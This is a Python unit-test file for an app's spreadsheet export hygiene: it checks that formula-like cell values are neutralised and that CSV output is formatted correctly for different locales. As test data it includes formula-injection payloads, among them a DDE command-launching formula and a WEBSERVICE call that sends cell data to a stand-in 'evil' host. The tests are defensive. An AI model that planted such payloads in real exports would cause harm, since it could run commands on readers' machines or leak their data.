"""Unit tests for spreadsheet formula neutralisation."""

import io
from decimal import Decimal

import pytest
from openpyxl import Workbook, load_workbook

from app.core.export_hygiene import defuse, defuse_worksheet, is_formula_like
from app.i18n.service import get_current_lang, set_current_lang


class TestIsFormulaLike:
    @pytest.mark.parametrize(
        'value',
        [
            "=cmd|'/c calc'!A1",
            '=WEBSERVICE("http://evil/?x="&A1)',
            '+1+1',
            '@SUM(A1)',
            '-cmd',
            '   =lead-space',
        ],
    )
    def test_flags_formula_starts(self, value):
        assert is_formula_like(value)

    @pytest.mark.parametrize(
        'value',
        ['Milk', '', 'a=b', '-12.5', '-3', '1,5', None, 42, 3.5],
    )
    def test_leaves_ordinary_values_alone(self, value):
        assert not is_formula_like(value)


class TestDefuse:
    def test_prefixes_risky_text_with_a_tab(self):
        assert defuse('=1+1') == '\t=1+1'

    def test_returns_safe_values_unchanged(self):
        assert defuse('Milk') == 'Milk'
        assert defuse('-12.5') == '-12.5'
        assert defuse(None) is None


class TestDefuseWorksheet:
    def test_formula_cell_becomes_text(self):
        workbook = Workbook()
        worksheet = workbook.active
        worksheet['A1'] = "=cmd|'/c calc'!A1"
        worksheet['A2'] = 'Milk'
        assert worksheet['A1'].data_type == 'f'

        defuse_worksheet(worksheet)

        buffer = io.BytesIO()
        workbook.save(buffer)
        buffer.seek(0)
        reloaded = load_workbook(buffer).active

        assert reloaded['A1'].data_type == 's'
        assert reloaded['A1'].value == "=cmd|'/c calc'!A1"
        assert reloaded['A2'].value == 'Milk'


def test_rows_to_csv_defuses_data_cells_and_leaves_the_header_alone():
    from app.core.csv_export import rows_to_csv

    text = rows_to_csv(['Name', 'Qty'], [["=cmd|'/c calc'!A1", 3], ['Milk', None]])

    lines = text.splitlines()
    assert lines[0] == 'Name,Qty'
    assert lines[1].startswith("\t=cmd|'/c calc'!A1,")
    assert lines[2] == 'Milk,'


@pytest.fixture
def read_in():
    """Set the request's language for one test."""
    previous = get_current_lang()
    yield set_current_lang
    set_current_lang(previous)


@pytest.mark.parametrize('lang', ['de', 'pl', 'fr'])
def test_a_file_for_a_reader_of_a_decimal_comma_opens_in_columns(read_in, lang):
    from app.core.csv_export import rows_to_csv

    read_in(lang)

    text = rows_to_csv(
        ['name', 'net', 'count'],
        [['Müller; Łódź', Decimal('-83.70'), 3], ['=1+1', 2.5, None]],
        for_reader=True,
    )

    assert text == (
        '\ufeffname;net;count\r\n"Müller; Łódź";-83,70;3\r\n\t=1+1;2,5;\r\n'
    )


@pytest.mark.parametrize(('lang', 'for_reader'), [('en', True), ('de', False)])
def test_the_form_with_commas_stays_for_english_and_for_programs(
    read_in, lang, for_reader
):
    from app.core.csv_export import rows_to_csv

    read_in(lang)

    text = rows_to_csv(
        ['name', 'net'], [['Milk', Decimal('-83.70')]], for_reader=for_reader
    )

    assert text == 'name,net\r\nMilk,-83.70\r\n'
